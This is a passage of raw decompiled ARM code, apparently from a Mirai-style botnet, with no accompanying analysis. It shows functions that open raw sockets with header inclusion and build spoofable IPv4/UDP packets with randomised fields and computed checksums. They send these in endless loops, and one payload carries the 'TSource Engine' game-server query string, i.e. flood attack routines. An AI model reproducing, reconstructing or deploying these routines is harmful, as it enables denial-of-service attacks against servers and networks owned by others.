              DAT_000872c8 = uVar11 ^ uVar45 << 0x11;
              DAT_000872bc = uVar27 ^ uVar26;
              puVar13[0x1a] = 0x578;
              *(char *)((int)puVar13 + 0x33) = (char)local_60;
              *(char *)(puVar13 + 0x19) = (char)(local_60 >> 8);
              uVar40 = 0x2a;
              *(uint *)(puVar13 + 0x1b) = uVar35 + uVar38;
              *(byte *)(puVar13 + 0x18) = ~(byte)(uVar33 >> 8);
              *(uint *)(puVar13 + 0x1d) = uVar39 + uVar26 + (uint)CARRY4(uVar35,uVar38);
              *(undefined8 *)((int)puVar13 + 0x1d) = uVar2;
              *(undefined8 *)((int)puVar13 + 0x25) = uVar1;
              cVar31 = '\x04';
              *(undefined1 *)(puVar13 + 0xe) = 7;
              uVar28 = (undefined1)(~uVar33 >> 0x18);
              *(byte *)((int)puVar13 + 0x2f) = ~(byte)(uVar33 >> 0x10);
              uVar12 = 0x3e;
              *(char *)((int)puVar13 + 0x31) = (char)~uVar33;
            }
            uVar12 = FUN_0005db10(uVar12);
            puVar13[1] = (short)uVar12;
            iVar9 = FUN_0005db10(uVar40);
            puVar13[0xc] = (short)iVar9;
            *(undefined1 *)(puVar13 + 0x17) = uVar28;
            *(char *)((int)puVar13 + 0x2d) = cVar31;
            puVar13[5] = 0;
            iVar29 = FUN_0005dbe8(*puVar13);
            iVar14 = FUN_0005dbe8(puVar13[1]);
            iVar15 = FUN_0005dbe8(puVar13[2]);
            iVar16 = FUN_0005dbe8(puVar13[3]);
            iVar17 = FUN_0005dbe8(puVar13[4]);
            iVar18 = FUN_0005dbe8(puVar13[5]);
            iVar19 = FUN_0005dbe8(puVar13[6]);
            iVar20 = FUN_0005dbe8(puVar13[7]);
            iVar21 = FUN_0005dbe8(puVar13[8]);
            iVar22 = FUN_0005dbe8(puVar13[9]);
            uVar11 = iVar29 + iVar14 + iVar15 + iVar16 + iVar17 + iVar18 + iVar19 + iVar20 + iVar21
                     + iVar22;
            if (0xffff < uVar11) {
              do {
                uVar11 = (uVar11 >> 0x10) + (uVar11 & 0xffff);
              } while (uVar11 >> 0x10 != 0);
            }
            iVar29 = 0;
            puVar13[5] = ~(ushort)uVar11;
            puVar13[0xd] = 0;
            uVar11 = FUN_0005dbe8(iVar9);
            uVar37 = *(uint *)(puVar13 + 6);
            uVar33 = *(uint *)(puVar13 + 8);
            if (1 < uVar11) {
              uVar39 = uVar11 - 3;
              iVar29 = 0;
              if (uVar11 < 3) {
                uVar39 = 0;
              }
              uVar34 = uVar11;
              puVar36 = puVar44;
              if (4 < uVar39) {
                auVar47 = ZEXT816(0);
                uVar30 = (uVar39 + 1 >> 1) + 1;
                uVar27 = uVar30 & 0x1fffc;
                uVar11 = uVar11 + uVar27 * -2;
                uVar39 = uVar27;
                do {
                  uVar48 = *(undefined8 *)puVar36;
                  puVar36 = puVar36 + 4;
                  uVar39 = uVar39 - 4;
                  auVar47 = VectorAdd(auVar47,uVar48,2,1);
                } while (uVar39 != 0);
                uVar48 = VectorAdd(auVar47._0_8_,auVar47._8_8_,4);
                puVar44 = puVar44 + uVar27;
                iVar29 = (int)uVar48 + (int)((ulonglong)uVar48 >> 0x20);
                uVar34 = uVar11;
                puVar36 = puVar44;
                if (uVar30 == uVar27) goto LAB_00044884;
              }
              do {
                puVar44 = puVar36 + 1;
                iVar29 = iVar29 + (uint)*puVar36;
                uVar11 = uVar34 - 2;
                bVar46 = 3 < uVar34;
                uVar34 = uVar11;
                puVar36 = puVar44;
              } while (bVar46);
            }
LAB_00044884:
            bVar46 = uVar11 == 1;
            if (bVar46) {
              uVar11 = (uint)(byte)*puVar44;
            }
            if (bVar46) {
              iVar29 = iVar29 + uVar11;
            }
            iVar14 = FUN_0005db10(*(undefined1 *)((int)puVar13 + 9));
            uVar11 = iVar9 + (uVar37 >> 0x10) + (uVar37 & 0xffff) + (uVar33 >> 0x10) +
                     (uVar33 & 0xffff) + iVar29 + iVar14;
            if (0xffff < uVar11) {
              do {
                uVar11 = (uVar11 >> 0x10) + (uVar11 & 0xffff);
              } while (uVar11 >> 0x10 != 0);
            }
            iVar9 = *(int *)(param_1 + 0x14);
            puVar13[0xd] = ~(ushort)uVar11;
            iVar9 = iVar9 + uVar43 * 0x18;
            *(undefined2 *)(iVar9 + 10) = puVar13[0xb];
            uVar12 = FUN_0005dbe8(uVar12);
            FUN_0005dc84(iVar8,puVar13,uVar12,0x4000,iVar9 + 8,0x10);
            iVar9 = *(int *)(param_1 + 0xc);
            uVar41 = uVar41 + 1;
            uVar43 = uVar41 & 0xff;
          } while ((int)uVar43 < iVar9);
        }
        if (iVar24 != 0) {
          FUN_00063a98();
          iVar9 = *(int *)(param_1 + 0xc);
        }
      } while( true );
    }
    FUN_00063784(iVar8);
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_0004490c @ 0004490c
// ---------------------------------------------------------

void FUN_0004490c(int param_1)

{
  bool bVar1;
  char cVar2;
  ushort uVar3;
  undefined2 uVar4;
  int iVar5;
  int iVar6;
  undefined2 *puVar7;
  undefined4 uVar8;
  uint uVar9;
  int iVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  uint uVar22;
  uint uVar23;
  uint uVar24;
  uint uVar25;
  char *pcVar26;
  uint uVar27;
  int extraout_r2;
  ushort *puVar28;
  byte bVar29;
  char *pcVar30;
  uint uVar31;
  uint uVar32;
  uint uVar33;
  uint *puVar34;
  uint uVar35;
  int iVar36;
  ushort *puVar37;
  uint uVar38;
  uint uVar39;
  int iVar40;
  uint uVar41;
  uint uVar42;
  bool bVar43;
  bool bVar44;
  bool bVar45;
  undefined1 auVar46 [16];
  undefined8 uVar47;
  uint local_9c;
  int local_90;
  uint local_84;
  uint local_80;
  uint local_74;
  uint local_70;
  uint local_6c;
  uint local_3c;
  undefined4 local_38;
  uint local_34;
  int local_30;
  int local_2c;
  
  pcVar30 = *(char **)(param_1 + 0x18);
  local_34 = 0;
  if (pcVar30 == (char *)0x0) {
    local_90 = 0;
    uVar39 = 0x200;
    uVar33 = 0;
    iVar19 = 0;
    local_9c = 0;
    iVar20 = 0;
    local_80 = 0;
    local_84 = 0;
    local_3c = 0;
    bVar1 = false;
    goto LAB_00044c9c;
  }
  iVar19 = 0;
  local_80 = 0;
  local_84 = 0;
  pcVar26 = pcVar30;
  if (0 < *(int *)(param_1 + 0x10)) {
    do {
      if (*pcVar26 == '\0') {
        if (*(undefined2 **)(pcVar30 + iVar19 * 0xc + 4) != (undefined2 *)0x0) {
          local_84 = FUN_0005dbe8(**(undefined2 **)(pcVar30 + iVar19 * 0xc + 4));
          goto LAB_000449b8;
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar26 = pcVar26 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar19);
    local_84 = 0;
  }
LAB_000449b8:
  if (0 < *(int *)(param_1 + 0x10)) {
    iVar19 = 0;
    pcVar26 = pcVar30;
    do {
      if (*pcVar26 == '\x01') {
        if (*(undefined2 **)(pcVar30 + iVar19 * 0xc + 4) != (undefined2 *)0x0) {
          local_80 = FUN_0005dbe8(**(undefined2 **)(pcVar30 + iVar19 * 0xc + 4));
          goto LAB_00044a10;
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar26 = pcVar26 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar19);
    local_80 = 0;
  }
LAB_00044a10:
  uVar39 = 0x200;
  if (0 < *(int *)(param_1 + 0x10)) {
    iVar19 = 0;
    pcVar26 = pcVar30;
    do {
      if (*pcVar26 == '\x02') {
        if (*(undefined2 **)(pcVar30 + iVar19 * 0xc + 4) != (undefined2 *)0x0) {
          uVar39 = FUN_0005dbe8(**(undefined2 **)(pcVar30 + iVar19 * 0xc + 4));
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar26 = pcVar26 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar19);
  }
  iVar19 = 0;
  local_3c = 0;
  local_9c = 0;
  pcVar26 = pcVar30;
  if (0 < *(int *)(param_1 + 0x10)) {
    do {
      if (*pcVar26 == '\x03') {
        if (*(undefined2 **)(pcVar30 + iVar19 * 0xc + 4) != (undefined2 *)0x0) {
          local_9c = FUN_0005dbe8(**(undefined2 **)(pcVar30 + iVar19 * 0xc + 4));
          goto LAB_00044ac4;
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar26 = pcVar26 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar19);
    local_9c = 0;
  }
LAB_00044ac4:
  if (0 < *(int *)(param_1 + 0x10)) {
    iVar19 = 0;
    pcVar26 = pcVar30;
    do {
      if (*pcVar26 == '\x04') {
        if (*(undefined2 **)(pcVar30 + iVar19 * 0xc + 4) != (undefined2 *)0x0) {
          local_3c = FUN_0005dbe8(**(undefined2 **)(pcVar30 + iVar19 * 0xc + 4));
          goto LAB_00044b1c;
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar26 = pcVar26 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar19);
    local_3c = 0;
  }
LAB_00044b1c:
  iVar20 = 0;
  iVar19 = 0;
  bVar1 = false;
  pcVar26 = pcVar30;
  if (*(int *)(param_1 + 0x10) < 1) {
LAB_00044b74:
    iVar20 = *(int *)(param_1 + 0x10);
    if (0 < iVar20) goto LAB_00044ba0;
LAB_00044b80:
    iVar20 = *(int *)(param_1 + 0x10);
  }
  else {
    do {
      if (*pcVar26 == '\t') {
        if (*(undefined4 **)(pcVar30 + iVar20 * 0xc + 4) != (undefined4 *)0x0) {
          iVar19 = FUN_0005dbe0(**(undefined4 **)(pcVar30 + iVar20 * 0xc + 4));
          goto LAB_00044b74;
        }
        break;
      }
      iVar20 = iVar20 + 1;
      pcVar26 = pcVar26 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar20);
    iVar19 = 0;
    iVar20 = *(int *)(param_1 + 0x10);
    if (iVar20 < 1) goto LAB_00044b80;
LAB_00044ba0:
    iVar21 = 0;
    pcVar26 = pcVar30;
    do {
      if (*pcVar26 == '\x05') {
        if (*(undefined4 **)(pcVar30 + iVar21 * 0xc + 4) != (undefined4 *)0x0) {
          cVar2 = FUN_0005dbe0(**(undefined4 **)(pcVar30 + iVar21 * 0xc + 4));
          bVar1 = cVar2 == '\0';
          goto LAB_00044bf4;
        }
        break;
      }
      iVar21 = iVar21 + 1;
      pcVar26 = pcVar26 + 0xc;
    } while (iVar20 != iVar21);
    bVar1 = false;
LAB_00044bf4:
    iVar20 = *(int *)(param_1 + 0x10);
  }
  if (0 < iVar20) {
    iVar21 = 0;
    pcVar26 = pcVar30;
    do {
      if (*pcVar26 == '\x06') {
        iVar20 = 0;
        local_90 = *(int *)(pcVar30 + iVar21 * 0xc + 4);
        uVar33 = *(uint *)(pcVar30 + iVar21 * 0xc + 8);
        if (bVar1) goto LAB_00044c68;
        goto LAB_00044c9c;
      }
      iVar21 = iVar21 + 1;
      pcVar26 = pcVar26 + 0xc;
    } while (iVar20 != iVar21);
  }
  local_90 = 0;
  uVar33 = 0;
  if (bVar1) {
LAB_00044c68:
    uVar22 = uVar33;
    if (local_90 == 0) {
      uVar22 = uVar39;
    }
    iVar20 = FUN_0003a1cc(uVar22 & 0xffff,local_9c,local_3c,local_90,&local_34);
  }
  else {
    iVar20 = 0;
    local_90 = 0;
  }
LAB_00044c9c:
  iVar21 = FUN_0005b388(*(undefined4 *)(param_1 + 0xc),4);
  if ((iVar21 != 0) && (iVar5 = FUN_0005ddb4(2,3,0x11), iVar5 != -1)) {
    local_38 = 1;
    iVar6 = FUN_0005dcb4(iVar5,0,3,&local_38,4);
    if (iVar6 != -1) {
      iVar6 = *(int *)(param_1 + 0xc);
      if (0 < iVar6) {
        uVar22 = uVar33;
        if (local_90 == 0) {
          uVar22 = uVar39;
        }
        iVar36 = 0;
        iVar40 = 0;
        do {
          iVar6 = *(int *)(param_1 + 0x14);
          puVar7 = (undefined2 *)FUN_0005b388(0x5e6,1);
          *(undefined2 **)(iVar21 + iVar40 * 4) = puVar7;
          FUN_00061b28(puVar7 + 1,0,0x5e4);
          puVar7[4] = 0x1140;
          *puVar7 = 0x45;
          *(undefined4 *)(puVar7 + 8) = *(undefined4 *)(iVar6 + iVar36);
          uVar35 = DAT_000872c0 ^ DAT_000872d0;
          puVar7[2] = (short)DAT_000872d0 + (short)DAT_000872b8;
          uVar31 = DAT_000872c4 ^ DAT_000872d4;
          uVar27 = DAT_000872c8 ^ DAT_000872b8;
          DAT_000872c8 = uVar27 ^ DAT_000872c0 << 0x11;
          uVar41 = DAT_000872cc ^ DAT_000872bc;
          DAT_000872d0 = uVar31 << 0xd | uVar35 >> 0x13;
          DAT_000872d4 = uVar35 << 0xd | uVar31 >> 0x13;
          DAT_000872cc = uVar41 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
          DAT_000872b8 = uVar35 ^ DAT_000872b8;
          DAT_000872bc = uVar31 ^ DAT_000872bc;
          DAT_000872c0 = uVar27 ^ DAT_000872c0;
          DAT_000872c4 = uVar41 ^ DAT_000872c4;
          uVar8 = FUN_00052090();
          *(undefined4 *)(puVar7 + 6) = uVar8;
          if (bVar1) {
            iVar20 = FUN_0003a1cc(uVar22 & 0xffff,local_9c,local_3c,local_90,&local_34);
            FUN_00036ff0(puVar7 + 0xe,iVar20,local_34);
          }
          iVar36 = iVar36 + 0x18;
          iVar40 = iVar40 + 1;
          iVar6 = *(int *)(param_1 + 0xc);
        } while (iVar40 < iVar6);
      }
      if (local_90 == 0) {
        uVar33 = uVar39;
      }
      uVar33 = uVar33 & 0xffff;
      uVar39 = local_9c;
      if (local_3c == 0) {
        uVar39 = uVar33;
      }
      if (local_9c == 0) {
        uVar39 = uVar33;
      }
      bVar43 = local_3c < local_9c;
      uVar22 = local_3c - local_9c;
      bVar44 = local_9c < local_3c;
      do {
        if (0 < iVar6) {
          iVar36 = 0;
          do {
            iVar6 = *(int *)(param_1 + 0x14);
            puVar7 = *(undefined2 **)(iVar21 + iVar36 * 4);
            if (!bVar1) {
              if (local_90 == 0) {
                uVar27 = uVar39;
                if (local_9c != 0 && bVar44) {
                  uVar31 = DAT_000872c8 ^ DAT_000872b8;
                  DAT_000872c8 = uVar31 ^ DAT_000872c0 << 0x11;
                  uVar27 = DAT_000872c0 ^ DAT_000872d0;
                  uVar41 = DAT_000872cc ^ DAT_000872bc;
                  uVar35 = DAT_000872c4 ^ DAT_000872d4;
                  DAT_000872cc = uVar41 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
                  bVar45 = CARRY4(DAT_000872d0,DAT_000872b8);
                  iVar40 = DAT_000872d0 + DAT_000872b8;
                  iVar20 = DAT_000872d4 + DAT_000872bc;
                  DAT_000872d4 = uVar27 << 0xd | uVar35 >> 0x13;
                  DAT_000872b8 = uVar27 ^ DAT_000872b8;
                  DAT_000872bc = uVar35 ^ DAT_000872bc;
                  DAT_000872c0 = uVar31 ^ DAT_000872c0;
                  DAT_000872c4 = uVar41 ^ DAT_000872c4;
                  DAT_000872d0 = uVar35 << 0xd | uVar27 >> 0x13;
                  FUN_00037550(iVar40,iVar20 + (uint)bVar45,uVar22 + 1,
                               (uint)(0xfffffffe < uVar22) - (uint)bVar43);
                  uVar27 = extraout_r2 + local_9c;
                }
                local_34 = uVar27;
                iVar20 = thunk_FUN_0005c234(uVar27);
                if (iVar20 == 0) {
                  iVar20 = 0;
                }
                else {
                  uVar35 = 0;
                  uVar31 = DAT_000872b8;
                  if (uVar27 < 8) {
                    if (uVar27 != 0) {
LAB_00045170:
                      uVar31 = DAT_000872c8 ^ DAT_000872b8;
                      DAT_000872c8 = uVar31 ^ DAT_000872c0 << 0x11;
                      uVar38 = DAT_000872cc ^ DAT_000872bc;
                      uVar41 = DAT_000872c0 ^ DAT_000872d0;
                      uVar32 = DAT_000872c4 ^ DAT_000872d4;
                      DAT_000872cc = uVar38 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
                      local_30 = DAT_000872d0 + DAT_000872b8;
                      local_2c = DAT_000872d4 + DAT_000872bc +
                                 (uint)CARRY4(DAT_000872d0,DAT_000872b8);
                      DAT_000872b8 = uVar41 ^ DAT_000872b8;
                      DAT_000872bc = uVar32 ^ DAT_000872bc;
                      DAT_000872c0 = uVar31 ^ DAT_000872c0;
                      DAT_000872c4 = uVar38 ^ DAT_000872c4;
                      DAT_000872d0 = uVar32 << 0xd | uVar41 >> 0x13;
                      DAT_000872d4 = uVar41 << 0xd | uVar32 >> 0x13;
                      FUN_00036ff0(iVar20 + uVar35,&local_30,uVar27 - uVar35);
                    }
                  }
                  else {
                    do {
                      *(int *)(iVar20 + uVar35) = DAT_000872d0 + uVar31;
                      uVar38 = DAT_000872cc ^ DAT_000872bc;
                      ((int *)(iVar20 + uVar35))[1] =
                           DAT_000872d4 + DAT_000872bc + (uint)CARRY4(DAT_000872d0,uVar31);
                      uVar32 = DAT_000872c4 ^ DAT_000872d4;
                      DAT_000872cc = uVar38 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
                      uVar41 = DAT_000872c0 ^ DAT_000872d0;
                      DAT_000872b8 = uVar41 ^ uVar31;
                      DAT_000872c4 = uVar38 ^ DAT_000872c4;
                      DAT_000872d4 = uVar41 << 0xd | uVar32 >> 0x13;
                      DAT_000872bc = uVar32 ^ DAT_000872bc;
                      DAT_000872d0 = uVar32 << 0xd | uVar41 >> 0x13;
                      uVar31 = DAT_000872c8 ^ uVar31;
                      DAT_000872c8 = uVar31 ^ DAT_000872c0 << 0x11;
                      DAT_000872c0 = uVar31 ^ DAT_000872c0;
                      uVar41 = uVar35 + 0x10;
                      uVar35 = uVar35 + 8;
                      uVar31 = DAT_000872b8;
                    } while (uVar41 <= uVar27);
                    if (uVar35 < uVar27) goto LAB_00045170;
                  }
                }
              }
              else {
                local_34 = uVar33;
                iVar20 = thunk_FUN_0005c234(uVar33);
                if (iVar20 == 0) {
                  iVar20 = 0;
                }
                else {
                  FUN_00036ff0(iVar20,local_90,uVar33);
                }
              }
              FUN_00036ff0(puVar7 + 0xe,iVar20,local_34);
            }
            puVar34 = (uint *)(iVar6 + iVar36 * 0x18);
            if ((char)puVar34[1] == ' ') {
              uVar23 = *puVar34;
              local_3c = DAT_000872c8;
            }
            else {
              bVar29 = 0x20 - (char)puVar34[1];
              uVar25 = FUN_0005db08(-1 << (uint)bVar29);
              uVar9 = DAT_000872d4;
              uVar42 = DAT_000872d0;
              uVar32 = DAT_000872cc;
              uVar38 = DAT_000872c8;
              uVar41 = DAT_000872c4;
              uVar35 = DAT_000872c0;
              uVar31 = DAT_000872bc;
              uVar27 = DAT_000872b8;
              uVar24 = puVar34[3];
              uVar23 = FUN_0005db08(DAT_000872d0 + DAT_000872b8 & ~(-1 << (uint)bVar29));
              uVar42 = uVar35 ^ uVar42;
              uVar23 = uVar23 | uVar24 & uVar25;
              uVar9 = uVar41 ^ uVar9;
              puVar34[3] = uVar23;
              DAT_000872d4 = uVar42 << 0xd | uVar9 >> 0x13;
              DAT_000872d0 = uVar9 << 0xd | uVar42 >> 0x13;
              uVar32 = uVar32 ^ uVar31;
              *puVar34 = uVar23;
              DAT_000872cc = uVar32 ^ (uVar41 << 0x11 | uVar35 >> 0xf);
              DAT_000872bc = uVar9 ^ uVar31;
              DAT_000872b8 = uVar42 ^ uVar27;
              uVar38 = uVar38 ^ uVar27;
              local_3c = uVar38 ^ uVar35 << 0x11;
              DAT_000872c4 = uVar32 ^ uVar41;
              DAT_000872c0 = uVar38 ^ uVar35;
            }
            uVar27 = local_34;
            local_6c = DAT_000872c4 ^ DAT_000872d4;
            *(uint *)(puVar7 + 8) = uVar23;
            puVar7[2] = (short)DAT_000872d0 + (short)DAT_000872b8;
            local_74 = DAT_000872c0 ^ DAT_000872d0;
            uVar41 = local_6c << 0xd | local_74 >> 0x13;
            uVar38 = local_74 << 0xd | local_6c >> 0x13;
            puVar37 = puVar7 + 10;
            uVar42 = DAT_000872cc ^ DAT_000872bc ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
            uVar32 = DAT_000872cc ^ DAT_000872bc ^ DAT_000872c4;
            local_6c = local_6c ^ DAT_000872bc;
            local_74 = local_74 ^ DAT_000872b8;
            local_70 = local_3c ^ DAT_000872b8 ^ DAT_000872c0 << 0x11;
            uVar35 = local_3c ^ DAT_000872b8 ^ DAT_000872c0;
            DAT_000872b8 = local_74;
            DAT_000872bc = local_6c;
            DAT_000872c0 = uVar35;
            DAT_000872c4 = uVar32;
            DAT_000872c8 = local_70;
            DAT_000872cc = uVar42;
            DAT_000872d0 = uVar41;
            DAT_000872d4 = uVar38;
            uVar8 = FUN_0005db10(local_34 + 0x1c & 0xffff);
            puVar7[1] = (short)uVar8;
            uVar31 = local_80;
            if (local_80 == 0) {
              uVar25 = uVar32 ^ uVar38;
              uVar9 = uVar35 ^ uVar41;
              DAT_000872d0 = uVar25 << 0xd | uVar9 >> 0x13;
              uVar38 = uVar9 << 0xd | uVar25 >> 0x13;
              uVar31 = uVar32 << 0x11;
              uVar32 = uVar42 ^ local_6c ^ uVar32;
              uVar42 = uVar42 ^ local_6c ^ (uVar31 | uVar35 >> 0xf);
              DAT_000872bc = uVar25 ^ local_6c;
              DAT_000872b8 = uVar9 ^ local_74;
              DAT_000872c0 = local_70 ^ local_74 ^ uVar35;
              DAT_000872c8 = local_70 ^ local_74 ^ uVar35 << 0x11;
              uVar31 = uVar41 + local_74 & 0xffff;
              uVar35 = DAT_000872c0;
              uVar41 = DAT_000872d0;
              DAT_000872c4 = uVar32;
              DAT_000872cc = uVar42;
              DAT_000872d4 = uVar38;
              local_74 = DAT_000872b8;
              local_70 = DAT_000872c8;
              local_6c = DAT_000872bc;
            }
            uVar3 = FUN_0005db10(uVar31);
            *puVar37 = uVar3;
            uVar31 = local_84;
            if (local_84 == 0) {
              uVar31 = uVar35 ^ uVar41;
              DAT_000872b8 = uVar31 ^ local_74;
              DAT_000872c8 = local_70 ^ local_74 ^ uVar35 << 0x11;
              DAT_000872c0 = local_70 ^ local_74 ^ uVar35;
              uVar38 = uVar32 ^ uVar38;
              DAT_000872bc = uVar38 ^ local_6c;
              DAT_000872cc = uVar42 ^ local_6c ^ (uVar32 << 0x11 | uVar35 >> 0xf);
              DAT_000872c4 = uVar42 ^ local_6c ^ uVar32;
              DAT_000872d4 = uVar31 << 0xd | uVar38 >> 0x13;
              DAT_000872d0 = uVar38 << 0xd | uVar31 >> 0x13;
              uVar31 = uVar41 + local_74 & 0xffff;
            }
            uVar4 = FUN_0005db10(uVar31);
            uVar31 = uVar27 + 8;
            puVar7[0xb] = uVar4;
            iVar6 = FUN_0005db10(uVar31 & 0xffff);
            puVar7[0xc] = (short)iVar6;
            puVar7[0xd] = 0;
            puVar7[5] = 0;
            iVar40 = FUN_0005dbe8(*puVar7);
            iVar10 = FUN_0005dbe8(puVar7[1]);
            iVar11 = FUN_0005dbe8(puVar7[2]);
            iVar12 = FUN_0005dbe8(puVar7[3]);
            iVar13 = FUN_0005dbe8(puVar7[4]);
            iVar14 = FUN_0005dbe8(puVar7[5]);
            iVar15 = FUN_0005dbe8(puVar7[6]);
            iVar16 = FUN_0005dbe8(puVar7[7]);
            iVar17 = FUN_0005dbe8(puVar7[8]);
            iVar18 = FUN_0005dbe8(puVar7[9]);
            uVar35 = iVar40 + iVar10 + iVar11 + iVar12 + iVar13 + iVar14 + iVar15 + iVar16 + iVar17
                     + iVar18;
            if (0xffff < uVar35) {
              do {
                uVar35 = (uVar35 >> 0x10) + (uVar35 & 0xffff);
              } while (uVar35 >> 0x10 != 0);
            }
            uVar41 = *(uint *)(puVar7 + 6);
            uVar35 = ~uVar35;
            iVar40 = 0;
            puVar7[5] = (short)uVar35;
            if (1 < (int)uVar31) {
              puVar28 = puVar37;
              if (uVar27 < 0xfffffffa) {
                auVar46 = ZEXT816(0);
                uVar35 = (uVar27 + 6 >> 1) + 1;
                uVar38 = uVar35 & 0xfffffffc;
                uVar31 = uVar31 + uVar38 * -2;
                uVar27 = uVar38;
                do {
                  uVar47 = *(undefined8 *)puVar28;
                  puVar28 = puVar28 + 4;
                  uVar27 = uVar27 - 4;
                  auVar46 = VectorAdd(auVar46,uVar47,2,1);
                } while (uVar27 != 0);
                uVar47 = VectorAdd(auVar46._0_8_,auVar46._8_8_,4);
                puVar37 = puVar37 + uVar38;
                iVar40 = (int)uVar47 + (int)((ulonglong)uVar47 >> 0x20);
                puVar28 = puVar37;
                if (uVar35 == uVar38) goto LAB_000456ec;
              }
              do {
                puVar37 = puVar28 + 1;
                uVar35 = uVar31 - 2;
                iVar40 = iVar40 + (uint)*puVar28;
                bVar45 = 3 < uVar31;
                uVar31 = uVar35;
                puVar28 = puVar37;
              } while (bVar45);
            }
LAB_000456ec:
            if (uVar31 == 1) {
              uVar35 = (uint)(byte)*puVar37;
            }
            if (uVar31 == 1) {
              iVar40 = iVar40 + uVar35;
            }
            iVar10 = FUN_0005db10(*(undefined1 *)((int)puVar7 + 9));
            uVar27 = iVar6 + (uVar41 >> 0x10) + (uVar41 & 0xffff) + (uVar23 >> 0x10) +
                     (uVar23 & 0xffff) + iVar40 + iVar10;
            if (0xffff < uVar27) {
              do {
                uVar27 = (uVar27 >> 0x10) + (uVar27 & 0xffff);
              } while (uVar27 >> 0x10 != 0);
            }
            puVar7[0xd] = ~(ushort)uVar27;
            uVar8 = FUN_0005dbe8(uVar8);
            FUN_0005dc84(iVar5,puVar7,uVar8,0,puVar34 + 2,0x10);
            if (!bVar1) {
              thunk_FUN_0005b784(iVar20);
            }
            iVar6 = *(int *)(param_1 + 0xc);
            iVar36 = iVar36 + 1;
          } while (iVar36 < iVar6);
        }
        if (iVar19 != 0) {
          FUN_00063a98();
          iVar6 = *(int *)(param_1 + 0xc);
        }
      } while( true );
    }
    FUN_00063784(iVar5);
  }
  FUN_0005b1f4(0);
  FUN_00060e90();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00045780 @ 00045780
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void FUN_00045780(int param_1)

{
  undefined8 uVar1;
  undefined8 uVar2;
  ushort uVar3;
  undefined2 uVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  undefined2 *puVar8;
  undefined4 uVar9;
  undefined8 *puVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  uint uVar19;
  uint *puVar20;
  uint uVar21;
  char *pcVar22;
  uint uVar23;
  byte bVar24;
  uint uVar25;
  uint uVar26;
  char *pcVar27;
  uint uVar28;
  uint uVar29;
  ushort *puVar30;
  ushort *puVar31;
  int iVar32;
  uint uVar33;
  int iVar34;
  int iVar35;
  uint uVar36;
  uint local_70;
  int local_6c;
  uint local_68;
  uint local_64;
  uint local_60;
  uint local_5c;
  uint local_58;
  uint local_54;
  int local_50;
  undefined4 local_3c;
  
  pcVar27 = *(char **)(param_1 + 0x18);
  if (pcVar27 == (char *)0x0) {
    uVar25 = 0x6987;
    uVar29 = 0;
    iVar32 = 0;
  }
  else {
    uVar25 = 0x6987;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar32 = 0;
      pcVar22 = pcVar27;
      do {
        if (*pcVar22 == '\0') {
          if (*(undefined2 **)(pcVar27 + iVar32 * 0xc + 4) != (undefined2 *)0x0) {
            uVar25 = FUN_0005dbe8(**(undefined2 **)(pcVar27 + iVar32 * 0xc + 4));
          }
          break;
        }
        iVar32 = iVar32 + 1;
        pcVar22 = pcVar22 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar32);
    }
    iVar32 = 0;
    uVar29 = 0;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar5 = 0;
      pcVar22 = pcVar27;
      do {
        if (*pcVar22 == '\x01') {
          uVar29 = 0;
          if (*(undefined2 **)(pcVar27 + iVar5 * 0xc + 4) != (undefined2 *)0x0) {
            uVar29 = FUN_0005dbe8(**(undefined2 **)(pcVar27 + iVar5 * 0xc + 4));
          }
          goto LAB_00045864;
        }
        iVar5 = iVar5 + 1;
        pcVar22 = pcVar22 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar5);
      uVar29 = 0;
    }
LAB_00045864:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar5 = 0;
      pcVar22 = pcVar27;
      do {
        if (*pcVar22 == '\t') {
          iVar32 = 0;
          if (*(undefined4 **)(pcVar27 + iVar5 * 0xc + 4) != (undefined4 *)0x0) {
            iVar32 = FUN_0005dbe0(**(undefined4 **)(pcVar27 + iVar5 * 0xc + 4));
          }
          goto LAB_000458bc;
        }
        iVar5 = iVar5 + 1;
        pcVar22 = pcVar22 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar5);
      iVar32 = 0;
    }
  }
LAB_000458bc:
  iVar5 = FUN_0005b388(*(undefined4 *)(param_1 + 0xc),4);
  if ((iVar5 != 0) && (iVar6 = FUN_0005ddb4(2,3,0x11), iVar6 != -1)) {
    local_3c = 1;
    iVar7 = FUN_0005dcb4(iVar6,0,3,&local_3c,4);
    if (iVar7 != -1) {
      iVar7 = *(int *)(param_1 + 0xc);
      uVar1 = s_TSource_Engine_0001566c._4_8_;
      uVar2 = _DAT_00015668;
      if (0 < iVar7) {
        iVar35 = 0;
        iVar34 = 0;
        do {
          iVar7 = *(int *)(param_1 + 0x14);
          puVar8 = (undefined2 *)FUN_0005b388(0x5e6,1);
          *(undefined2 **)(iVar5 + iVar34 * 4) = puVar8;
